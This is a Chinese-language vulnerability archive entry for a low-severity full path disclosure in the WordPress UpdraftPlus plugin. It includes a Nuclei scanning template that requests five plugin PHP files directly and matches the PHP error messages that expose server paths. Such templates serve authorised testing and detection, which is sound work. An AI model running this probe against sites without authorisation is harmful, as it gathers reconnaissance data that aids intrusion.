---
title: 'wp-updraftplus-fpd: WordPress UpdraftPlus - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress UpdraftPlus
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-updraftplus-fpd.yaml
biupoc_url: https://poc.biu.life/ti/4QZhjyymLTzujI4USyc9oGFQTldEfc0zGK_qS1CEB4EnuTQOt5BwKF-JU9r_i9LZMJqMV56zY_H2i4XW803N54bsfAOmE1yxgzS28hLXuFlykw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-updraftplus-fpd.yaml
- https://s4e.io/tools/wordpress-updraftplus-full-path-disclosure-scanner
---

# wp-updraftplus-fpd: WordPress UpdraftPlus - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4QZhjyymLTzujI4USyc9oGFQTldEfc0zGK_qS1CEB4EnuTQOt5BwKF-JU9r_i9LZMJqMV56zY_H2i4XW803N54bsfAOmE1yxgzS28hLXuFlykw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress UpdraftPlus
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin UpdraftPlus files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-updraftplus-fpd

info:
  name: WordPress UpdraftPlus - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin UpdraftPlus files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/updraftplus/
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="/wp-content/plugins/updraftplus"
  tags: wp,wordpress,wp-plugin,fpd,updraftplus,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/updraftplus/admin.php"
      - "{{BaseURL}}/wp-content/plugins/updraftplus/class-updraftplus.php"
      - "{{BaseURL}}/wp-content/plugins/updraftplus/restorer.php"
      - "{{BaseURL}}/wp-content/plugins/updraftplus/backup.php"
      - "{{BaseURL}}/wp-content/plugins/updraftplus/includes/class-commands.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "updraftplus")'
        condition: and
# digest: 4a0a004730450220682ce8ff70a09ee197529726833cb7e6808747bc7cfdffd75763ef148260633b022100c65d333e5a22106ee7a7012ea41b58ab42048f5ebb7bd4d02de0d32722891643:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-updraftplus-fpd-wordpress-updraftplus-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-updraftplus-fpd-wordpress-updraftplus-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-updraftplus-fpd.yaml
- https://s4e.io/tools/wordpress-updraftplus-full-path-disclosure-scanner
